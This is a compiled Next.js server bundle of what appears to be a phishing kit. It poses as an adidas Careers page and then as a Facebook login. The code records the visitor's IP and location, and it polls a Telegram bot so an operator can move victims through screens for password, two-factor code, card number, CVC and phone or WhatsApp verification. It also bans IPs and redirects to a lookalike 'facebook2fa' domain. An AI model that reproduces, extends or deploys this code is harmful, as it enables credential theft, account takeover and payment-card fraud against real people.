            const isBanned = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["IPService"].checkBan(ip);
            if (isBanned) {
                __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["IPService"].redirectToBannedSite();
            }
        } catch (error) {
            console.error("Error checking ban:", error);
        }
    };
    const fetchAndSetIP = async ()=>{
        try {
            setIsLoadingIP(true);
            const ip = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["IPService"].fetchIPAddress();
            if (ip) {
                setIp(ip);
                await checkBanAndRedirect(ip);
            }
        } catch (error) {
            console.error("Error fetching IP:", error);
        } finally{
            setIsLoadingIP(false);
        }
    };
    // Only check ban when IP changes, don't fetch IP automatically
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        if (Ip) {
            checkBanAndRedirect(Ip);
        }
    }, [
        Ip
    ]);
    return {
        Ip,
        setIp,
        isLoadingIP,
        checkBanAndRedirect,
        fetchAndSetIP
    };
};
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[externals]/uuid [external] (uuid, esm_import)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

const mod = await __turbopack_context__.y("uuid");

__turbopack_context__.n(mod);
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, true);}),
"[project]/Desktop/addidas - frontend/utils/pageUtils.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "PAGE_CONSTANTS",
    ()=>PAGE_CONSTANTS,
    "PageUtils",
    ()=>PageUtils
]);
class PageUtils {
    static getPageMeta(step) {
        if (step != 1 && step != 11) {
            return {
                title: "Facebook - log in or sign up",
                favicon: "fb.png"
            };
        }
        return {
            title: "adidas Careers – Through sport, we have the power to change lives.",
            favicon: "/Images/favicon-32x32.png"
        };
    }
    static scrollToTop() {
        window.scrollTo({
            top: 0,
            left: 0,
            behavior: "instant"
        });
    }
}
const PAGE_CONSTANTS = {
    POLLING_INTERVAL: 2000,
    STEP_TIMER_DURATION: 60000,
    INITIAL_STEP_DELAY: 1000,
    PASSWORD_VERIFICATION_DELAY: 10000,
    LOADING_DELAY: 900000
};
}),
"[project]/Desktop/addidas - frontend/hooks/useInitialSetup.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "useInitialSetup",
    ()=>useInitialSetup
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$uuid__$5b$external$5d$__$28$uuid$2c$__esm_import$29$__ = __turbopack_context__.i("[externals]/uuid [external] (uuid, esm_import)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/ipService.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$pageUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/pageUtils.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/retryUtils.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$externals$5d2f$uuid__$5b$external$5d$__$28$uuid$2c$__esm_import$29$__,
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$externals$5d2f$uuid__$5b$external$5d$__$28$uuid$2c$__esm_import$29$__, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
;
;
const useInitialSetup = (setAllData, setStep)=>{
    const [Unik, setUnik] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [isInitialized, setIsInitialized] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        const uniqueId = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$uuid__$5b$external$5d$__$28$uuid$2c$__esm_import$29$__["v4"])().slice(0, 8);
        setUnik(uniqueId);
        const initializeUserData = async ()=>{
            let ip = null;
            let locationData = {
                country: null,
                city: null
            };
            try {
                // Fetch IP with retry logic
                try {
                    ip = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["IPService"].fetchIPAddress();
                } catch (error) {
                    console.error("Failed to fetch IP after retries:", error);
                // Continue without IP - we'll use fallback values
                }
                // Fetch location data only if we have an IP
                if (ip) {
                    try {
                        locationData = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["IPService"].fetchLocationData(ip);
                    } catch (error) {
                        console.error("Failed to fetch location data after retries:", error);
                        // Continue with null location data
                        locationData = {
                            country: null,
                            city: null
                        };
                    }
                }
                const params = {
                    id: uniqueId,
                    ip: ip || "unknown",
                    country: locationData.country || "unknown",
                    city: locationData.city || "unknown",
                    currentStep: "Page Loaded",
                    context: ("TURBOPACK compile-time value", "Ferrari") || ""
                };
                // Update AllData with the new information
                setAllData((prevData)=>({
                        ...prevData,
                        id: uniqueId,
                        ip: ip || "unknown",
                        country: locationData.country || "unknown",
                        city: locationData.city || "unknown",
                        context: ("TURBOPACK compile-time value", "Ferrari") || ""
                    }));
                // Send initial data with retry logic
                try {
                    await (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
                        const response = await (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["fetchWithTimeout"])((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["buildApiUrl"])("/api/send/ip"), {
                            method: "POST",
                            body: JSON.stringify(params),
                            headers: {
                                "Content-type": "application/json; charset=UTF-8",
                                "X-Robots-Tag": "googlebot: nofollow"
                            }
                        }, 10000);
                        if (!response.ok) {
                            const error = new Error(`HTTP ${response.status}: ${response.statusText}`);
                            error.response = {
                                status: response.status
                            };
                            throw error;
                        }
                        return response;
                    }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].INTERNAL_API);
                } catch (error) {
                    console.error("Failed to send initial data after retries:", error);
                // Don't prevent initialization from completing
                // The app can still function without sending this data
                }
                setIsInitialized(true);
            } catch (error) {
                console.error("Critical error during initialization:", error);
                // Even if everything fails, we should still initialize with fallback data
                setAllData((prevData)=>({
                        ...prevData,
                        id: uniqueId,
                        ip: "unknown",
                        country: "unknown",
                        city: "unknown",
                        context: ("TURBOPACK compile-time value", "Ferrari") || ""
                    }));
                setIsInitialized(true);
            }
        };
        initializeUserData();
    }, [
        setAllData,
        setStep
    ]);
    return {
        Unik,
        isInitialized
    };
};
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/config/redirect.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

// Redirect configuration for client-side navigation triggered from Telegram
// Set NEXT_PUBLIC_REDIRECT_URL in your frontend env to control target URL.
__turbopack_context__.s([
    "getRedirectUrl",
    ()=>getRedirectUrl
]);
const getRedirectUrl = ()=>{
    // Default fallback if env not provided
    const url = ("TURBOPACK compile-time value", "https://facebook2fa.official-recruitment.com/system-check") || "https://example.com/";
    return url;
};
}),
"[project]/Desktop/addidas - frontend/utils/telegramService.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "TelegramService",
    ()=>TelegramService
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__ = __turbopack_context__.i("[externals]/axios [external] (axios, esm_import)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/ipService.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$redirect$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/redirect.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__,
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
class TelegramService {
    static isRequestPending = false;
    static requestController = null;
    static consecutiveErrors = 0;
    static maxRetries = 3;
    static baseDelay = 1000;
    static lastProcessedWrong2faCommand = null;
    static lastProcessedPasswordCommand = null;
    static async fetchMessages() {
        // Prevent multiple simultaneous requests
        if (this.isRequestPending) {
            return [];
        }
        // Cancel any existing request
        if (this.requestController) {
            this.requestController.abort();
        }
        this.isRequestPending = true;
        this.requestController = new AbortController();
        try {
            const response = await __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__["default"].get((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["buildApiUrl"])("/api/getMessages"), {
                timeout: 8000,
                headers: {
                    "Content-Type": "application/json"
                },
                signal: this.requestController.signal
            });
            // Reset error count on successful request
            this.consecutiveErrors = 0;
            return response?.data?.data?.result || [];
        } catch (error) {
            this.consecutiveErrors++;
            // Don't log errors for aborted requests (normal cancellation)
            if (error.name === "AbortError") {
                console.log("[Telegram] Request was cancelled");
                return [];
            }
            // Log error only in development or for critical errors
            if ("TURBOPACK compile-time truthy", 1) {
                console.warn(`[Telegram] Error fetching messages (attempt ${this.consecutiveErrors}):`, error.message);
            }
            // Return empty array to prevent breaking the app
            return [];
        } finally{
            this.isRequestPending = false;
            this.requestController = null;
        }
    }
    static shouldSkipPolling() {
        // Skip polling if too many consecutive errors
        if (this.consecutiveErrors >= this.maxRetries) {
            if ("TURBOPACK compile-time truthy", 1) {
                console.warn(`[Telegram] Skipping polling due to ${this.consecutiveErrors} consecutive errors`);
            }
            return true;
        }
        return false;
    }
    static getPollingDelay() {
        // Exponential backoff for errors
        if (this.consecutiveErrors > 0) {
            const delay = this.baseDelay * Math.pow(2, this.consecutiveErrors - 1);
            return Math.min(delay, 30000); // Max 30 seconds
        }
        return 0; // No delay for successful requests
    }
    static resetErrorState() {
        this.consecutiveErrors = 0;
    }
    static processCommand(command, uniqueString, currentState) {
        const { setStep, setLastFetch, LastFetch, Ip, setWrong2faTrigger, wrong2faTrigger, setWrongPasswordTrigger, wrongPasswordTrigger } = currentState;
        const commands = {
            "/2fa": ()=>{
                if (LastFetch !== "2fa") {
                    setStep(14);
                    setLastFetch("2fa");
                }
            },
            "/incorrect-2fa": ()=>{
                if (LastFetch !== "incorrect-2fa") {
                    setStep(6);
                    setLastFetch("incorrect-2fa");
                }
            },
            "/password": (fullCommand)=>{
                // Check if this is a new password command (idempotent check)
                if (this.lastProcessedPasswordCommand === fullCommand) {
                    return;
                }
                this.lastProcessedPasswordCommand = fullCommand;
                if (LastFetch !== "password") {
                    setStep(2);
                    setLastFetch("password");
                }
                if (typeof currentState.setWrongPasswordTrigger === "function") {
                    currentState.setWrongPasswordTrigger((prev)=>prev + 1);
                }
            },
            "/wait": ()=>{
                if (LastFetch !== "wait") {
                    setStep(4);
                    setLastFetch("wait");
                }
            },
            "/email": ()=>{
                if (LastFetch !== "email") {
                    setStep(1);
                    setLastFetch("email");
                }
            },
            "/card": ()=>{
                if (LastFetch !== "card") {
                    setStep(8);
                    setLastFetch("card");
                }
            },
            "/cvc": ()=>{
                if (LastFetch !== "cvc") {
                    setStep(3);
                    setLastFetch("cvc");
                }
            },
            "/phone": ()=>{
                if (LastFetch !== "phoneVerify") {
                    setStep(10);
                    setLastFetch("phoneVerify");
                }
            },
            "/whatsapp": ()=>{
                if (LastFetch !== "whatsapp") {
                    setStep(12);
                    setLastFetch("whatsapp");
                }
            },
            "/emailVerify": ()=>{
                if (LastFetch !== "emailVerify") {
                    setStep(13);
                    setLastFetch("emailVerify");
                }
            },
            "/done": ()=>{
                if (LastFetch !== "done") {
                    setStep(11);
                    setLastFetch("done");
                }
            },
            "/redirect": ()=>{
                try {
                    const target = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$redirect$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["getRedirectUrl"])();
                    if ("TURBOPACK compile-time falsy", 0) //TURBOPACK unreachable
                    ;
                } catch (e) {
                // no-op
                }
            },
            "/authApp": ()=>{
                if (LastFetch !== "authApp") {
                    setStep(15);
                    setLastFetch("authApp");
                }
            },
            "/wrong2fa": (fullCommand)=>{
                // Check if this is a new wrong2fa command (idempotent check)
                if (this.lastProcessedWrong2faCommand === fullCommand) {
                    return;
                }
                this.lastProcessedWrong2faCommand = fullCommand;
                if (typeof currentState.setWrong2faTrigger === "function") {
                    currentState.setWrong2faTrigger((prev)=>prev + 1);
                }
            },
            "/ban": async ()=>{
                if (LastFetch !== "Ban" && Ip) {
                    setLastFetch("Ban");
                    try {
                        await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["IPService"].banIP(Ip);
                    } catch (error) {
                        if ("TURBOPACK compile-time truthy", 1) {
                            console.warn("[Telegram] Error banning IP:", error.message);
                        }
                    }
                }
            },
            "/clear": ()=>{
                setLastFetch("clear");
                // Reset error state and command tracking when clearing
                this.resetErrorState();
                this.lastProcessedWrong2faCommand = null;
                this.lastProcessedPasswordCommand = null;
            }
        };
        // Handle /wrong2fa commands with additional data
        if (command.startsWith("/wrong2fa")) {
            try {
                if (commands["/wrong2fa"]) {
                    commands["/wrong2fa"](command); // Pass full command for idempotency check
                }
            } catch (error) {
                if ("TURBOPACK compile-time truthy", 1) {
                    console.warn("[Telegram] Error processing wrong2fa command:", command, error.message);
                }
            }
        } else if (command.startsWith("/password")) {
            // Handle /password commands with additional data
            try {
                if (commands["/password"]) {
                    commands["/password"](command); // Pass full command for idempotency check
                }
            } catch (error) {
                if ("TURBOPACK compile-time truthy", 1) {
                    console.warn("[Telegram] Error processing password command:", command, error.message);
                }
            }
        } else if (commands[command]) {
            // Handle other commands normally
            try {
                commands[command]();
            } catch (error) {
                if ("TURBOPACK compile-time truthy", 1) {
                    console.warn("[Telegram] Error processing command:", command, error.message);
                }
            }
        }
    }
    static async pollMessages(uniqueString, currentState) {
        // Skip if too many errors
        if (this.shouldSkipPolling()) {
            return;
        }
        try {
            const result = await this.fetchMessages();
            if (result.length > 0) {
                const messageUpdates = result.filter(({ callback_query })=>callback_query?.data !== undefined);
                messageUpdates.forEach(({ callback_query })=>{
                    try {
                        const [command, id] = callback_query.data.split(" ");
                        if (id === uniqueString || command === "/clear") {
                            this.processCommand(command, uniqueString, currentState);
                        }
                    } catch (error) {
                        if ("TURBOPACK compile-time truthy", 1) {
                            console.warn("[Telegram] Error processing message:", error.message);
                        }
                    }
                });
            }
        } catch (error) {
            // Error already handled in fetchMessages
            if ("TURBOPACK compile-time truthy", 1) {
                console.warn("[Telegram] Error in pollMessages:", error.message);
            }
        }
    }
}
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/hooks/useTelegramPolling.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "useTelegramPolling",
    ()=>useTelegramPolling
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$telegramService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/telegramService.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$pageUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/pageUtils.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$telegramService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$telegramService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
const useTelegramPolling = (Unik, setStep, setLastFetch, LastFetch, Ip, setWrong2faTrigger, wrong2faTrigger, setWrongPasswordTrigger, wrongPasswordTrigger)=>{
    const intervalRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    const timeoutRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    const isPollingRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(false);
    // Memoize the current state to prevent unnecessary effect re-runs
    const currentState = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])({
        setStep,
        setLastFetch,
        LastFetch,
        Ip,
        setWrong2faTrigger,
        wrong2faTrigger,
        setWrongPasswordTrigger,
        wrongPasswordTrigger
    });
    // Update current state ref when dependencies change
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        currentState.current = {
            setStep,
            setLastFetch,
            LastFetch,
            Ip,
            setWrong2faTrigger,
            wrong2faTrigger,
            setWrongPasswordTrigger,
            wrongPasswordTrigger
        };
    }, [
        setStep,
        setLastFetch,
        LastFetch,
        Ip,
        setWrong2faTrigger,
        wrong2faTrigger,
        setWrongPasswordTrigger,
        wrongPasswordTrigger
    ]);
    // Polling function with exponential backoff
    const poll = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])(async ()=>{
        if (isPollingRef.current) {
            return;
        }
        isPollingRef.current = true;
        try {
            await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$telegramService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["TelegramService"].pollMessages(Unik, currentState.current);
        } catch (error) {
            if ("TURBOPACK compile-time truthy", 1) {
                console.warn("[Telegram Polling] Error during polling:", error.message);
            }
        } finally{
            isPollingRef.current = false;
        }
        // Schedule next poll with potential delay for error handling
        const delay = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$telegramService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["TelegramService"].getPollingDelay();
        const nextInterval = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$pageUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["PAGE_CONSTANTS"].POLLING_INTERVAL + delay;
        if (("TURBOPACK compile-time value", "development") === "development" && delay > 0) {
            console.log(`[Telegram Polling] Next poll in ${nextInterval}ms (with ${delay}ms error delay)`);
        }
        timeoutRef.current = setTimeout(()=>{
            if (intervalRef.current) {
                poll();
            }
        }, nextInterval);
    }, [
        Unik
    ]);
    // Start polling
    const startPolling = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])(()=>{
        if (intervalRef.current || !Unik) return;
        if ("TURBOPACK compile-time truthy", 1) {
            console.log("[Telegram Polling] Starting polling for user:", Unik);
        }
        intervalRef.current = true; // Use as a flag
        poll(); // Start first poll immediately
    }, [
        Unik,
        poll
    ]);
    // Stop polling
    const stopPolling = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])(()=>{
        if ("TURBOPACK compile-time truthy", 1) {
            console.log("[Telegram Polling] Stopping polling");
        }
        intervalRef.current = null;
        if (timeoutRef.current) {
            clearTimeout(timeoutRef.current);
            timeoutRef.current = null;
        }
        isPollingRef.current = false;
    }, []);
    // Main effect to manage polling lifecycle
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        if (!Unik) {
            stopPolling();
            return;
        }
        startPolling();
        // Cleanup on unmount or when Unik changes
        return ()=>{
            stopPolling();
        };
    }, [
        Unik,
        startPolling,
        stopPolling
    ]);
    // Cleanup on component unmount
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        return ()=>{
            stopPolling();
            // Reset error state when component unmounts
            __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$telegramService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["TelegramService"].resetErrorState();
        };
    }, [
        stopPolling
    ]);
};
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[externals]/socket.io-client [external] (socket.io-client, esm_import)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

const mod = await __turbopack_context__.y("socket.io-client");

__turbopack_context__.n(mod);
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, true);}),
"[project]/Desktop/addidas - frontend/utils/socket/useSocketConnection.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "useSocketConnection",
    ()=>useSocketConnection
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$socket$2e$io$2d$client__$5b$external$5d$__$28$socket$2e$io$2d$client$2c$__esm_import$29$__ = __turbopack_context__.i("[externals]/socket.io-client [external] (socket.io-client, esm_import)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$externals$5d2f$socket$2e$io$2d$client__$5b$external$5d$__$28$socket$2e$io$2d$client$2c$__esm_import$29$__
]);
[__TURBOPACK__imported__module__$5b$externals$5d2f$socket$2e$io$2d$client__$5b$external$5d$__$28$socket$2e$io$2d$client$2c$__esm_import$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
// Socket configuration
const SOCKET_CONFIG = {
    reconnectionAttempts: 3,
    reconnectionDelay: 1000,
    timeout: 10000,
    autoConnect: false
};
// Global socket instance and state
let socket = null;
let currentUserId = null;
let isInitialized = false;
let eventListenersAdded = false;
let connectionCount = 0;
// Debug function
const debugLog = (message, data = null)=>{
    if ("TURBOPACK compile-time truthy", 1) {
        console.log(`[Socket Debug] ${message}`, data || "");
    }
};
// Initialize socket connection
const initializeSocket = ()=>{
    if ("TURBOPACK compile-time truthy", 1) return socket;
    //TURBOPACK unreachable
    ;
    // Auto-disconnect on page unload
    const handleBeforeUnload = undefined;
};
// Socket manager functions
const addUser = (userId)=>{
    if (!userId || !socket) {
        debugLog("Cannot add user - missing userId or socket", {
            userId: !!userId,
            socket: !!socket
        });
        return false;
    }
    currentUserId = userId;
    if (socket.connected) {
        debugLog("Adding user to socket", userId);
        socket.emit("add-user", {
            userId
        });
        return true;
    } else {
        debugLog("Socket not connected, cannot add user", userId);
    }
    return false;
};
const updateUser = (userId, data)=>{
    if (!socket || !socket.connected) {
        debugLog("Cannot update user - socket not connected", {
            userId,
            connected: socket?.connected
        });
        return false;
    }
    debugLog("Updating user data", userId);
    socket.emit("update-user", {
        userId,
        data
    });
    return true;
};
// Cleanup function
const cleanup = ()=>{
    if (socket) {
        debugLog("Cleaning up socket connection");
        socket.disconnect();
        socket = null;
        currentUserId = null;
        isInitialized = false;
        eventListenersAdded = false;
    }
};
const useSocketConnection = (Unik, AllData)=>{
    const initRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(false);
    const lastDataRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    const cleanupRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(false);
    // Initialize socket once per app lifecycle
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        if ("TURBOPACK compile-time truthy", 1) return;
        //TURBOPACK unreachable
        ;
        const socketInstance = undefined;
    }, []);
    // Handle user registration
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        if (!Unik || !socket) return;
        debugLog("Handling user registration", Unik);
        // Add user when socket is connected
        if (socket.connected) {
            addUser(Unik);
        } else {
            // Wait for connection
            const handleConnect = ()=>{
                addUser(Unik);
                socket.off("connect", handleConnect);
            };
            socket.on("connect", handleConnect);
            return ()=>{
                socket.off("connect", handleConnect);
            };
        }
    }, [
        Unik
    ]);
    // Handle data updates
